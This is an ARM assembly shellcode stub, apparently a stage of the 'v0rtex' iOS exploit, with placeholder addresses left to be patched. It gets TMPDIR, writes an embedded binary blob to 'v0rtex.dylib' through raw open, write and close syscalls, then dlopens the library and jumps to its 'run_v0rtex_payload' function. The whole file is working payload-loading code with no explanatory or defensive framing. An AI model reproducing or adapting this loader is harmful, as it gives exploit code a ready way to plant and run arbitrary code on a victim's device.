.syntax unified
.arm
.text
    adr r0, envname
    ldr r3, =0x11111111
    blx r3
    mov r4, r0
    ldr r5, =0xBBBBBBBB
    mov r0, r5
    mov r1, r4
1:  ldrb r2, [r1], #1
    strb r2, [r0], #1
    cmp r2, #0
    bne 1b
    sub r0, r0, #1
    adr r1, fname
2:  ldrb r2, [r1], #1
    strb r2, [r0], #1
    cmp r2, #0
    bne 2b
    mov r0, r5
    ldr r1, =0x601
    ldr r2, =0x1ed
    mov r12, #5
    svc #0x80
    mov r6, r0
    mov r0, r6
    ldr r1, =0x77777777
    ldr r2, =0x88888888
    mov r12, #4
    svc #0x80
    mov r0, r6
    mov r12, #6
    svc #0x80
    mov r0, r5
    mov r1, #2
    ldr r3, =0x55555555
    blx r3
    mov r4, r0
    cmp r4, #0
    beq fail
    mov r0, r4
    adr r1, sym
    ldr r3, =0x66666666
    blx r3
    mov r5, r0
    cmp r5, #0
    beq fail
    ldr r0, =0x99999999
    ldr r1, =0xAAAAAAAA
    blx r5
fail:
    b fail
envname: .asciz "TMPDIR"
fname:  .asciz "v0rtex.dylib"
sym:    .asciz "run_v0rtex_payload"
.balign 4
